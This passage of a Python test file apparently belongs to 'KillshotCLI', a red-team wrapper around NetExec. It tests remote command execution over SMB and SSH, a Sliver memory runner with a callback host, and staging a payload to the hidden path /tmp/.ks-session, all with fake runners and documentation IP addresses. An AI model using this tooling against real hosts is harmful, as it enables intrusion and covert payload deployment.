        cleaned = cli._clean("account-secret module-secret")
        self.assertNotIn("account-secret", cleaned)
        self.assertNotIn("module-secret", cleaned)

    def test_tool_output_removes_nonprinting_control_characters(self):
        args = parse_args(["-M", "sharpdpapi", "generate"])
        cli = KillshotCLI(args)
        cleaned = cli._clean("description\x00\nprogress\x07\ttab\nline\x1b[31mred\x1b[0m")
        self.assertEqual(cleaned, "description\nprogress\ttab\nlinered")
        self.assertNotIn("\x00", cleaned)

    def test_ssh_linux_rejects_windows_only_memory_runner(self):
        args = parse_args([
            "ssh", "192.0.2.10", "-u", "root", "-p", "secret",
            "-M", "sliver", "execute", "--lhost", "192.0.2.20",
        ])
        runner = FakeRunner("linux")
        with self.assertRaisesRegex(Exception, "supports Windows targets only"):
            KillshotCLI(args, runner=runner, ops_factory=FakeOps, output=lambda _line: None).run()

    def test_inventory_module_is_visible_and_read_only(self):
        listing = module_list()
        help_text = module_help("inventory")
        self.assertIn("inventory", listing)
        self.assertIn("read-only", help_text.lower())
        self.assertIn("execute", help_text)

    def test_inventory_executes_one_transparent_command_and_prints_payload(self):
        class InventoryRunner(FakeRunner):
            def execute(self, protocol, target, username, password, extra=None, timeout=45):
                extra = list(extra or [])
                self.calls.append((protocol, target, username, password, extra))
                if not extra:
                    return completed(f"{protocol.upper()} {target} 22 host [+] operator:******** Windows 11\n")
                if "-x" in extra:
                    return completed(
                        f"{protocol.upper()} {target} 22 host [+] Host: LAB-WIN11\n"
                        f"{protocol.upper()} {target} 22 host [+] User: lab\\operator\n"
                        f"{protocol.upper()} {target} 22 host [+] OS: Microsoft Windows 11\n"
                    )
                return completed()

        args = parse_args([
            "ssh", "192.0.2.10", "-u", "root", "-p", "secret",
            "-M", "inventory", "execute",
        ])
        output = []
        runner = InventoryRunner("windows")
        result = KillshotCLI(args, runner=runner, output=output.append).run()
        self.assertEqual(result, 0)
        rendered = "\n".join(output)
        self.assertIn("Host: LAB-WIN11", rendered)
        self.assertIn("User: lab\\operator", rendered)
        self.assertNotIn("secret", rendered)
        command_calls = [call for call in runner.calls if "-x" in call[4]]
        self.assertEqual(len(command_calls), 1)
        command = command_calls[0][4][command_calls[0][4].index("-x") + 1]
        self.assertIn("Get-CimInstance Win32_OperatingSystem", command)
        self.assertNotIn("EncodedCommand", command)


class ExecutionProviderCompatibilityTests(unittest.TestCase):
    def test_options_help_does_not_require_target_or_username(self):
        args = parse_args(["smb", "-M", "enum_av", "--options"])

        self.assertTrue(args.show_module_options)
        self.assertEqual(args.targets, [])
        self.assertEqual(args.modules, ["enum_av"])

    def test_ssh_powershell_uses_native_nxc_transport(self):
        args = parse_args([
            "ssh", "192.0.2.10", "-u", "analyst", "-p", "fixture-secret",
            "-X", "[Environment]::OSVersion.VersionString",
        ])
        runner = FakeRunner()
        self.assertEqual(KillshotCLI(args, runner=runner, output=lambda _text: None).run(), 0)
        self.assertIn("-X", runner.calls[0][4])
        self.assertIn("[Environment]::OSVersion.VersionString", runner.calls[0][4])

    def test_parser_accepts_netexec_cmd_execution(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "-x", "whoami /all",
        ])
        self.assertEqual(args.execute_cmd, "whoami /all")
        self.assertEqual(args.execute_powershell, "")


    def test_parser_accepts_netexec_powershell_execution(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "-X", "Get-ComputerInfo",
        ])
        self.assertEqual(args.execute_powershell, "Get-ComputerInfo")
        self.assertEqual(args.execute_cmd, "")

    def test_runner_command_preserves_execution_timeout_configuration(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "--execution-timeout", "123", "-X", "Get-ComputerInfo",
        ])
        runner = FakeRunner()
        cli = KillshotCLI(args, runner=runner, output=lambda _line: None)
        self.assertEqual(cli.run(), 0)
        self.assertEqual(cli.args.execution_timeout, 123)
        self.assertIn("Get-ComputerInfo", runner.calls[0][4])

    def test_existing_stager_routes_through_injected_provider(self):
        from killshot_execution import ExecutionResult

        class RecordingProvider:
            def __init__(self):
                self.stages = []

            def execute(self, request):
                return ExecutionResult(output="Detached PID: 42", returncode=0)

            def stage(self, request):
                self.stages.append(request)

        args = parse_args([
            "ssh", "192.0.2.10", "-u", "analyst", "-p", "secret",
        ])
        provider = RecordingProvider()
        cli = KillshotCLI(
            args, runner=FakeRunner(), execution_provider=provider,
            output=lambda _line: None,
        )
        with tempfile.TemporaryDirectory() as tmp:
            payload = Path(tmp) / "runner"
            payload.write_bytes(b"runner")
            cli._launch_netexec(payload, "ks-session", "linux")

        self.assertEqual(provider.stages[0].local.name, "runner")
        self.assertEqual(provider.stages[0].remote, "/tmp/.ks-session")

    def test_windows_cmd_execution_routes_through_native_nxc(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "-x", "whoami",
        ])
        runner = FakeRunner()
        self.assertEqual(KillshotCLI(args, runner=runner, output=lambda _line: None).run(), 0)
        self.assertIn("-x", runner.calls[0][4])
        self.assertIn("whoami", runner.calls[0][4])

    def test_windows_powershell_execution_routes_through_native_nxc(self):
        args = parse_args([
            "smb", "192.0.2.10", "-u", "analyst", "-p", "secret",
            "-X", "Get-Location",
        ])
        runner = FakeRunner()
        self.assertEqual(KillshotCLI(args, runner=runner, output=lambda _line: None).run(), 0)
        self.assertIn("-X", runner.calls[0][4])
        self.assertIn("Get-Location", runner.calls[0][4])


if __name__ == "__main__":
    unittest.main()
